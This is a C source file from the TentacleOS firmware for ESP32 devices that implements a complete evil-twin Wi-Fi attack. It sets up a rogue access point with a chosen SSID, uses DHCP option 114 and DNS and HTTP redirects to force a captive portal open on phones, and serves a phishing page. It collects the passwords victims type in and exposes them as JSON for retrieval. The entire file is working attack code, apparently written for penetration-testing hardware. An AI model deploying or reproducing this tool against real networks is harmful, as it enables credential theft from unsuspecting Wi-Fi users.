// Copyright (c) 2025 HIGH CODE LLC
//
// TentacleOS is free software: you can redistribute it and/or modify
// it under the terms of the GNU General Public License as published by
// the Free Software Foundation, either version 3 of the License, or
// (at your option) any later version.
//
// TentacleOS is distributed in the hope that it will be useful,
// but WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE. See the
// GNU General Public License for more details.
//
// You should have received a copy of the GNU General Public License
// along with TentacleOS. If not, see <https://www.gnu.org/licenses/>.

#include "evil_twin.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "esp_err.h"
#include "esp_heap_caps.h"
#include "esp_log.h"
#include "esp_netif.h"
#include "freertos/FreeRTOS.h"
#include "freertos/semphr.h"
#include "freertos/task.h"

#include "sys_prio.h"

#include "cJSON.h"
#include "dns_server.h"
#include "http_server_service.h"
#include "spi_protocol.h"
#include "storage_assets.h"
#include "tos_flash_paths.h"
#include "wifi_service.h"

static const char *TAG = "EVIL_TWIN";

#define PATH_HTML_INDEX          FLASH_CAPTIVE_HTML_INDEX
#define PATH_HTML_THANKS         FLASH_CAPTIVE_HTML_THANKS
#define TMPL_SLOT_COUNT          2U
#define TMPL_BUF_MAX             SPI_WIFI_EVIL_TWIN_TMPL_MAX_SIZE
#define STORAGE_MUTEX_TIMEOUT_MS 5000U
#define ATTACK_START_DELAY_MS    1000U
#define MAX_PASSWORD_LEN         64U
#define MAX_CAPTURES             32U
#define POST_BODY_MAX            512U
#define TEMPLATE_PATH_MAX        128U
#define SSID_BUF_MAX             33U
#define CONTENT_TYPE_HTML_UTF8   "text/html; charset=utf-8"
#define CONTENT_TYPE_JSON_UTF8   "application/json; charset=utf-8"
#define CACHE_CTRL_NO_STORE      "no-cache, no-store, must-revalidate"
#define START_TASK_STACK_BYTES   4096U

typedef struct {
  char *buf;
  size_t size;
  size_t offset;
} evil_twin_slot_t;

typedef struct {
  uint8_t remaining;
  uint8_t min_cont;
  uint8_t max_cont;
} evil_twin_utf8_validator_t;

typedef struct {
  char items[MAX_CAPTURES][MAX_PASSWORD_LEN];
  size_t count;
} evil_twin_capture_list_t;

static portMUX_TYPE s_init_lock = portMUX_INITIALIZER_UNLOCKED;
static SemaphoreHandle_t s_storage_mutex = NULL;
static char s_current_template_path[TEMPLATE_PATH_MAX] = PATH_HTML_INDEX;
static bool s_has_password = false;
static char s_last_password[MAX_PASSWORD_LEN];
static evil_twin_capture_list_t *s_captures = NULL;

static evil_twin_slot_t s_slots[TMPL_SLOT_COUNT];
static uint8_t s_active_slot = SPI_WIFI_EVIL_TWIN_TMPL_INDEX;

static char s_pending_ssid[SSID_BUF_MAX];
static char s_pending_template[TEMPLATE_PATH_MAX];
static char s_captive_portal_uri[32];

static bool ensure_storage_mutex(void);
static void free_slot_locked(uint8_t slot);
static void free_captures_locked(void);
static bool utf8_feed(evil_twin_utf8_validator_t *state, const uint8_t *buf, size_t len);
static bool utf8_finish(const evil_twin_utf8_validator_t *state);
static bool template_is_valid_utf8(const char *buf, size_t size);
static int hex_value(char ch);
static void url_decode(const char *src, char *out_dst, size_t dst_size);
static void record_capture_locked(const char *password);
static esp_err_t send_portal_html(httpd_req_t *req, uint8_t slot, const char *fallback_path);
static esp_err_t submit_post_handler(httpd_req_t *req);
static esp_err_t passwords_get_handler(httpd_req_t *req);
static esp_err_t captive_portal_get_handler(httpd_req_t *req);
static esp_err_t captive_404_handler(httpd_req_t *req, httpd_err_code_t err);
static void register_evil_twin_handlers(void);

void evil_twin_start_attack(const char *ssid) {
  evil_twin_start_attack_with_template(ssid, PATH_HTML_INDEX);
}

// Bringing the portal up (Wi-Fi stop/AP switch + settle delay + DNS/HTTP start)
// takes ~1.5 s. Running it inline in the SPI dispatch blocks the bridge that long
// and the P4's start command times out, so it never heartbeats and the session
// watchdog tears the portal down. Do the heavy start on a task so the dispatch
// returns immediately with the session id.
static void evil_twin_start_task(void *arg) {
  (void)arg;
  evil_twin_start_attack_with_template(s_pending_ssid,
                                       s_pending_template[0] ? s_pending_template : NULL);
  vTaskDelete(NULL);
}

void evil_twin_start_attack_async(const char *ssid, const char *template_path) {
  if (ssid == NULL)
    return;
  strncpy(s_pending_ssid, ssid, sizeof(s_pending_ssid) - 1);
  s_pending_ssid[sizeof(s_pending_ssid) - 1] = '\0';
  if (template_path != NULL) {
    strncpy(s_pending_template, template_path, sizeof(s_pending_template) - 1);
    s_pending_template[sizeof(s_pending_template) - 1] = '\0';
  } else {
    s_pending_template[0] = '\0';
  }
  xTaskCreatePinnedToCore(evil_twin_start_task,
                          "evil_start",
                          START_TASK_STACK_BYTES,
                          NULL,
                          SYS_PRIO_SERVICE_LO,
                          NULL,
                          SYS_CORE_MAIN);
}

// RFC 7710 (DHCP option 114): advertise the captive-portal URL in the DHCP offer.
// Modern clients - notably Samsung One UI, which ignores the HTTP/HTTPS probe
// heuristics and just reports "connected, no internet" - read this and surface the
// sign-in page directly. The URI buffer must stay alive: esp_netif stores the
// pointer, not a copy.
static void set_captive_portal_dhcp_option(void) {
  esp_netif_t *netif = esp_netif_get_handle_from_ifkey("WIFI_AP_DEF");
  if (netif == NULL) {
    ESP_LOGW(TAG, "AP netif not found; cannot set DHCP captive-portal option");
    return;
  }
  esp_netif_ip_info_t ip_info;
  if (esp_netif_get_ip_info(netif, &ip_info) != ESP_OK)
    return;
  snprintf(
      s_captive_portal_uri, sizeof(s_captive_portal_uri), "http://" IPSTR, IP2STR(&ip_info.ip));

  esp_netif_dhcps_stop(netif);
  esp_err_t err = esp_netif_dhcps_option(netif,
                                         ESP_NETIF_OP_SET,
                                         ESP_NETIF_CAPTIVEPORTAL_URI,
                                         s_captive_portal_uri,
                                         strlen(s_captive_portal_uri));
  esp_netif_dhcps_start(netif);
  ESP_LOGI(TAG,
           "DHCP captive-portal URI (option 114): %s (%s)",
           s_captive_portal_uri,
           esp_err_to_name(err));
}

void evil_twin_start_attack_with_template(const char *ssid, const char *template_path) {
  if (ssid == NULL || ssid[0] == '\0')
    return;
  if (!ensure_storage_mutex()) {
    ESP_LOGE(TAG, "Failed to create storage mutex");
    return;
  }
  ESP_LOGI(TAG, "Starting Evil Twin: %s", ssid);

  if (!storage_assets_is_mounted()) {
    storage_assets_init();
  }

  if (xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) == pdTRUE) {
    const char *path =
        (template_path != NULL && template_path[0] != '\0') ? template_path : PATH_HTML_INDEX;
    strncpy(s_current_template_path, path, sizeof(s_current_template_path) - 1);
    s_current_template_path[sizeof(s_current_template_path) - 1] = '\0';
    s_has_password = false;
    s_last_password[0] = '\0';
    free_captures_locked();
    xSemaphoreGive(s_storage_mutex);
  }

  wifi_service_change_to_hotspot(ssid);
  set_captive_portal_dhcp_option();
  start_dns_server();
  vTaskDelay(pdMS_TO_TICKS(ATTACK_START_DELAY_MS));

  register_evil_twin_handlers();
  ESP_LOGI(TAG, "Attack active and Mutex ready.");
}

void evil_twin_stop_attack(void) {
  stop_http_server();
  stop_dns_server();
  if (ensure_storage_mutex() &&
      xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) == pdTRUE) {
    for (uint8_t slot = 0; slot < TMPL_SLOT_COUNT; ++slot)
      free_slot_locked(slot);
    s_active_slot = SPI_WIFI_EVIL_TWIN_TMPL_INDEX;
    free_captures_locked();
    s_has_password = false;
    s_last_password[0] = '\0';
    xSemaphoreGive(s_storage_mutex);
  }
  ESP_LOGI(TAG, "Evil Twin logic stopped.");
}

void evil_twin_reset_capture(void) {
  if (!ensure_storage_mutex())
    return;
  if (xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) == pdTRUE) {
    s_has_password = false;
    s_last_password[0] = '\0';
    free_captures_locked();
    xSemaphoreGive(s_storage_mutex);
  }
}

bool evil_twin_has_password(void) {
  bool has = false;
  if (ensure_storage_mutex() &&
      xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) == pdTRUE) {
    has = s_has_password;
    xSemaphoreGive(s_storage_mutex);
  }
  return has;
}

void evil_twin_get_last_password(char *out, size_t len) {
  if (out == NULL || len == 0)
    return;
  out[0] = '\0';
  if (ensure_storage_mutex() &&
      xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) == pdTRUE) {
    strncpy(out, s_last_password, len - 1);
    out[len - 1] = '\0';
    xSemaphoreGive(s_storage_mutex);
  }
}

esp_err_t evil_twin_tmpl_begin(uint16_t total_size) {
  return evil_twin_tmpl_begin_slot(total_size, SPI_WIFI_EVIL_TWIN_TMPL_INDEX);
}

esp_err_t evil_twin_tmpl_begin_slot(uint16_t total_size, uint8_t slot) {
  size_t template_size = total_size;
  if (slot >= TMPL_SLOT_COUNT || template_size == 0U || template_size > TMPL_BUF_MAX) {
    ESP_LOGE(TAG, "Template begin invalid: slot=%u size=%u", slot, total_size);
    return ESP_ERR_INVALID_ARG;
  }
  if (!ensure_storage_mutex())
    return ESP_ERR_NO_MEM;
  if (xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) != pdTRUE)
    return ESP_ERR_TIMEOUT;

  free_slot_locked(slot);
  char *buf = heap_caps_malloc(template_size + 1U, MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
  if (buf == NULL) {
    xSemaphoreGive(s_storage_mutex);
    ESP_LOGE(TAG, "Failed to allocate %u bytes in PSRAM for template slot %u", total_size, slot);
    return ESP_ERR_NO_MEM;
  }
  buf[0] = '\0';
  s_slots[slot].buf = buf;
  s_slots[slot].size = template_size;
  s_slots[slot].offset = 0;
  s_active_slot = slot;
  xSemaphoreGive(s_storage_mutex);

  ESP_LOGI(TAG, "Template upload started: slot=%u size=%u bytes", slot, total_size);
  return ESP_OK;
}

esp_err_t evil_twin_tmpl_chunk(const uint8_t *data, uint8_t len) {
  if (data == NULL || len == 0)
    return ESP_ERR_INVALID_ARG;
  if (!ensure_storage_mutex())
    return ESP_ERR_INVALID_STATE;
  if (xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) != pdTRUE)
    return ESP_ERR_TIMEOUT;

  evil_twin_slot_t *slot = &s_slots[s_active_slot];
  if (slot->buf == NULL || slot->size == 0) {
    xSemaphoreGive(s_storage_mutex);
    return ESP_ERR_INVALID_STATE;
  }
  if (len > slot->size - slot->offset) {
    xSemaphoreGive(s_storage_mutex);
    ESP_LOGE(TAG, "Template chunk overflow: slot=%u len=%u", s_active_slot, len);
    return ESP_ERR_INVALID_SIZE;
  }

  memcpy(slot->buf + slot->offset, data, len);
  slot->offset += len;
  if (slot->offset == slot->size) {
    slot->buf[slot->size] = '\0';
    if (!template_is_valid_utf8(slot->buf, slot->size)) {
      ESP_LOGE(TAG, "Template upload rejected: invalid UTF-8 or embedded NUL");
      free_slot_locked(s_active_slot);
      xSemaphoreGive(s_storage_mutex);
      return ESP_ERR_INVALID_ARG;
    }
    ESP_LOGI(TAG,
             "Template upload complete: slot=%u size=%u bytes",
             s_active_slot,
             (unsigned)slot->size);
  }
  xSemaphoreGive(s_storage_mutex);
  return ESP_OK;
}

esp_err_t evil_twin_tmpl_clear(uint8_t slot) {
  if (slot > SPI_WIFI_EVIL_TWIN_TMPL_ALL)
    return ESP_ERR_INVALID_ARG;
  if (!ensure_storage_mutex())
    return ESP_ERR_NO_MEM;
  if (xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) != pdTRUE)
    return ESP_ERR_TIMEOUT;

  if (slot == SPI_WIFI_EVIL_TWIN_TMPL_ALL) {
    for (uint8_t i = 0; i < TMPL_SLOT_COUNT; ++i)
      free_slot_locked(i);
    s_active_slot = SPI_WIFI_EVIL_TWIN_TMPL_INDEX;
  } else {
    free_slot_locked(slot);
    if (s_active_slot == slot)
      s_active_slot = SPI_WIFI_EVIL_TWIN_TMPL_INDEX;
  }
  xSemaphoreGive(s_storage_mutex);
  return ESP_OK;
}

static bool ensure_storage_mutex(void) {
  SemaphoreHandle_t created = NULL;
  portENTER_CRITICAL(&s_init_lock);
  bool needs_create = (s_storage_mutex == NULL);
  portEXIT_CRITICAL(&s_init_lock);
  if (!needs_create)
    return true;

  created = xSemaphoreCreateMutex();
  if (created == NULL)
    return false;

  portENTER_CRITICAL(&s_init_lock);
  if (s_storage_mutex == NULL) {
    s_storage_mutex = created;
    created = NULL;
  }
  portEXIT_CRITICAL(&s_init_lock);

  if (created != NULL)
    vSemaphoreDelete(created);
  return true;
}

static void free_slot_locked(uint8_t slot) {
  if (slot >= TMPL_SLOT_COUNT)
    return;
  if (s_slots[slot].buf != NULL) {
    free(s_slots[slot].buf);
    s_slots[slot].buf = NULL;
  }
  s_slots[slot].size = 0;
  s_slots[slot].offset = 0;
}

static void free_captures_locked(void) {
  if (s_captures != NULL) {
    free(s_captures);
    s_captures = NULL;
  }
}

static bool utf8_feed(evil_twin_utf8_validator_t *state, const uint8_t *buf, size_t len) {
  for (size_t i = 0; i < len; ++i) {
    uint8_t byte = buf[i];
    if (byte == 0x00U)
      return false;

    if (state->remaining > 0U) {
      if (byte < state->min_cont || byte > state->max_cont)
        return false;
      state->remaining--;
      state->min_cont = 0x80U;
      state->max_cont = 0xBFU;
      continue;
    }

    if (byte <= 0x7FU) {
      continue;
    }
    if (byte >= 0xC2U && byte <= 0xDFU) {
      state->remaining = 1U;
      state->min_cont = 0x80U;
      state->max_cont = 0xBFU;
    } else if (byte == 0xE0U) {
      state->remaining = 2U;
      state->min_cont = 0xA0U;
      state->max_cont = 0xBFU;
    } else if ((byte >= 0xE1U && byte <= 0xECU) || byte == 0xEEU || byte == 0xEFU) {
      state->remaining = 2U;
      state->min_cont = 0x80U;
      state->max_cont = 0xBFU;
    } else if (byte == 0xEDU) {
      state->remaining = 2U;
      state->min_cont = 0x80U;
      state->max_cont = 0x9FU;
    } else if (byte == 0xF0U) {
      state->remaining = 3U;
      state->min_cont = 0x90U;
      state->max_cont = 0xBFU;
    } else if (byte >= 0xF1U && byte <= 0xF3U) {
      state->remaining = 3U;
      state->min_cont = 0x80U;
      state->max_cont = 0xBFU;
    } else if (byte == 0xF4U) {
      state->remaining = 3U;
      state->min_cont = 0x80U;
      state->max_cont = 0x8FU;
    } else {
      return false;
    }
  }
  return true;
}

static bool utf8_finish(const evil_twin_utf8_validator_t *state) {
  return state->remaining == 0U;
}

static bool template_is_valid_utf8(const char *buf, size_t size) {
  if (buf == NULL || size == 0U)
    return false;
  evil_twin_utf8_validator_t state = {0U, 0x80U, 0xBFU};
  return utf8_feed(&state, (const uint8_t *)buf, size) && utf8_finish(&state);
}

static int hex_value(char ch) {
  if (ch >= '0' && ch <= '9')
    return ch - '0';
  if (ch >= 'a' && ch <= 'f')
    return 10 + (ch - 'a');
  if (ch >= 'A' && ch <= 'F')
    return 10 + (ch - 'A');
  return -1;
}

static void url_decode(const char *src, char *out_dst, size_t dst_size) {
  if (src == NULL || out_dst == NULL || dst_size == 0)
    return;
  size_t out_pos = 0;
  for (size_t i = 0; src[i] != '\0' && out_pos + 1 < dst_size; ++i) {
    if (src[i] == '+') {
      out_dst[out_pos++] = ' ';
    } else if (src[i] == '%' && src[i + 1] != '\0' && src[i + 2] != '\0') {
      int hi = hex_value(src[i + 1]);
      int lo = hex_value(src[i + 2]);
      if (hi >= 0 && lo >= 0) {
        out_dst[out_pos++] = (char)((hi << 4) | lo);
        i += 2;
      } else {
        out_dst[out_pos++] = src[i];
      }
    } else {
      out_dst[out_pos++] = src[i];
    }
  }
  out_dst[out_pos] = '\0';
}

static void record_capture_locked(const char *password) {
  strncpy(s_last_password, password, sizeof(s_last_password) - 1);
  s_last_password[sizeof(s_last_password) - 1] = '\0';
  s_has_password = true;

  if (s_captures == NULL) {
    s_captures = heap_caps_calloc(1, sizeof(*s_captures), MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
    if (s_captures == NULL) {
      ESP_LOGE(TAG, "Failed to allocate capture buffer in PSRAM");
      return;
    }
  }
  if (s_captures->count < MAX_CAPTURES) {
    strncpy(s_captures->items[s_captures->count], password, MAX_PASSWORD_LEN - 1);
    s_captures->items[s_captures->count][MAX_PASSWORD_LEN - 1] = '\0';
    s_captures->count++;
  }
}

static esp_err_t send_portal_html(httpd_req_t *req, uint8_t slot, const char *fallback_path) {
  httpd_resp_set_type(req, CONTENT_TYPE_HTML_UTF8);
  httpd_resp_set_hdr(req, "Connection", "close");
  httpd_resp_set_hdr(req, "Cache-Control", CACHE_CTRL_NO_STORE);

  char path_copy[TEMPLATE_PATH_MAX] = PATH_HTML_INDEX;
  if (ensure_storage_mutex() &&
      xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) == pdTRUE) {
    if (slot < TMPL_SLOT_COUNT && s_slots[slot].buf != NULL && s_slots[slot].size > 0 &&
        s_slots[slot].offset >= s_slots[slot].size) {
      esp_err_t err =
          http_service_send_response(req, s_slots[slot].buf, (ssize_t)s_slots[slot].size);
      xSemaphoreGive(s_storage_mutex);
      return err;
    }
    if (fallback_path != NULL && fallback_path[0] != '\0') {
      strncpy(path_copy, fallback_path, sizeof(path_copy) - 1);
      path_copy[sizeof(path_copy) - 1] = '\0';
    } else {
      strncpy(path_copy, s_current_template_path, sizeof(path_copy) - 1);
      path_copy[sizeof(path_copy) - 1] = '\0';
    }
    xSemaphoreGive(s_storage_mutex);
  } else if (fallback_path != NULL && fallback_path[0] != '\0') {
    strncpy(path_copy, fallback_path, sizeof(path_copy) - 1);
    path_copy[sizeof(path_copy) - 1] = '\0';
  }

  size_t size = 0;
  char *html = (char *)storage_assets_load_file(path_copy, &size);
  if (html != NULL) {
    esp_err_t err = http_service_send_response(req, html, (ssize_t)size);
    free(html);
    return err;
  }
  http_service_send_error(req, HTTP_STATUS_NOT_FOUND_404, "Portal HTML not found");
  return ESP_FAIL;
}

static esp_err_t submit_post_handler(httpd_req_t *req) {
  char buf[POST_BODY_MAX];
  size_t total = 0;
  size_t expected = (req->content_len > 0 && (size_t)req->content_len < sizeof(buf))
                        ? (size_t)req->content_len
                        : sizeof(buf) - 1U;
  while (total < expected) {
    int ret = httpd_req_recv(req, buf + total, expected - total);
    if (ret == HTTPD_SOCK_ERR_TIMEOUT)
      continue;
    if (ret <= 0)
      break;
    total += (size_t)ret;
  }
  if (total == 0)
    return ESP_FAIL;
  buf[total] = '\0';

  char encoded[MAX_PASSWORD_LEN * 3] = {0};
  if (http_service_query_key_value(buf, "password", encoded, sizeof(encoded)) == ESP_OK) {
    char password[MAX_PASSWORD_LEN] = {0};
    url_decode(encoded, password, sizeof(password));
    if (password[0] != '\0' && ensure_storage_mutex() &&
        xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) == pdTRUE) {
      // Keep captured passwords in RAM only on C5; P4 pulls them over SPI and
      // persists them to /sdcard/wifi/captive_portal/passwords.json.
      record_capture_locked(password);
      xSemaphoreGive(s_storage_mutex);
      ESP_LOGI(TAG, "Password captured (held in RAM for P4 pull)");
    }
  }

  return send_portal_html(req, SPI_WIFI_EVIL_TWIN_TMPL_THANKS, PATH_HTML_THANKS);
}

static esp_err_t passwords_get_handler(httpd_req_t *req) {
  if (!http_service_request_is_loopback(req))
    return http_service_send_error(req, HTTP_STATUS_FORBIDDEN_403, "Local access required");
  httpd_resp_set_type(req, CONTENT_TYPE_JSON_UTF8);
  httpd_resp_set_hdr(req, "Connection", "close");
  httpd_resp_set_hdr(req, "Cache-Control", CACHE_CTRL_NO_STORE);

  char *json_str = NULL;
  if (ensure_storage_mutex() &&
      xSemaphoreTake(s_storage_mutex, pdMS_TO_TICKS(STORAGE_MUTEX_TIMEOUT_MS)) == pdTRUE) {
    if (s_captures != NULL && s_captures->count > 0) {
      cJSON *root = cJSON_CreateArray();
      if (root != NULL) {
        for (size_t i = 0; i < s_captures->count; ++i) {
          cJSON *entry = cJSON_CreateObject();
          if (entry != NULL) {
            cJSON_AddStringToObject(entry, "password", s_captures->items[i]);
            cJSON_AddItemToArray(root, entry);
          }
        }
        json_str = cJSON_PrintUnformatted(root);
        cJSON_Delete(root);
      }
    }
    xSemaphoreGive(s_storage_mutex);
  }

  if (json_str != NULL) {
    esp_err_t err = http_service_send_response(req, json_str, HTTPD_RESP_USE_STRLEN);
    free(json_str);
    return err;
  }

  return http_service_send_response(req, "[]", HTTPD_RESP_USE_STRLEN);
}

static esp_err_t captive_portal_get_handler(httpd_req_t *req) {
  char host[64] = {0};
  httpd_req_get_hdr_value_str(req, "Host", host, sizeof(host));
  ESP_LOGI(TAG, "http: GET %s host=%s -> portal 200", req->uri, host);

  return send_portal_html(req, SPI_WIFI_EVIL_TWIN_TMPL_INDEX, NULL);
}

static esp_err_t captive_404_handler(httpd_req_t *req, httpd_err_code_t err) {
  (void)err;
  ESP_LOGI(TAG, "http-404: %s method=%d -> 303 /", req->uri, req->method);
  // IDF captive_portal example parity: funnel every unmatched request to the root
  // with a 303 See Other AND a body. The example notes a bare redirect is not
  // enough - iOS (and stricter clients) need content in the response to flag a
  // portal. The OS probe (/generate_204, ...) sees the redirect instead of its
  // expected marker and pops the sign-in page.
  httpd_resp_set_status(req, "303 See Other");
  httpd_resp_set_hdr(req, "Location", "/");
  httpd_resp_set_hdr(req, "Connection", "close");
  httpd_resp_send(req, "Redirect to the captive portal", HTTPD_RESP_USE_STRLEN);
  return ESP_OK;
}

static void register_evil_twin_handlers(void) {
  start_web_server();
  httpd_uri_t submit_uri = {.uri = "/submit", .method = HTTP_POST, .handler = submit_post_handler};
  http_service_register_uri(&submit_uri);

  httpd_uri_t passwords_uri = {
      .uri = "/passwords", .method = HTTP_GET, .handler = passwords_get_handler};
  http_service_register_uri(&passwords_uri);

  httpd_uri_t root_uri = {.uri = "/", .method = HTTP_GET, .handler = captive_portal_get_handler};
  http_service_register_uri(&root_uri);

  // No "/*" catch-all: unmatched paths (the OS probes) fall through to the 404
  // handler, which 303-redirects them to "/" like the IDF example does.
  http_service_register_404_handler(captive_404_handler);
}
